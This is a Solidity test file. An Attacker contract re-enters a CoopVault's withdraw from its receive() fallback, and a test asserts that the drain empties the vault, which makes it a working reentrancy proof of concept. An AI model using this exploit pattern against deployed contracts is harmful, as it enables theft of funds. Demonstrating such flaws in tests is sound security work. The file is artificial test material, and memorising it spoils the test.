// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {CoopVault} from "./CoopVault.sol";

interface Vm {
    function deal(address account, uint256 amount) external;
}

contract Attacker {
    CoopVault public vault;
    uint256 public calls;

    constructor(CoopVault vault_) {
        vault = vault_;
    }

    function attack() external payable {
        vault.deposit{value: msg.value}();
        vault.withdraw();
    }

    receive() external payable {
        if (calls++ < 1) vault.withdraw();
    }
}

contract CoopVaultTest {
    Vm private constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    CoopVault private vault;
    Attacker private attacker;

    function setUp() public {
        vault = new CoopVault();
        attacker = new Attacker(vault);
        vm.deal(address(this), 2 ether);
        vault.deposit{value: 1 ether}();
    }

    function testReentrancyDrainsVault() public {
        attacker.attack{value: 1 ether}();
        require(address(vault).balance == 0, "vault not drained");
        require(address(attacker).balance == 2 ether, "wrong attacker balance");
    }
}
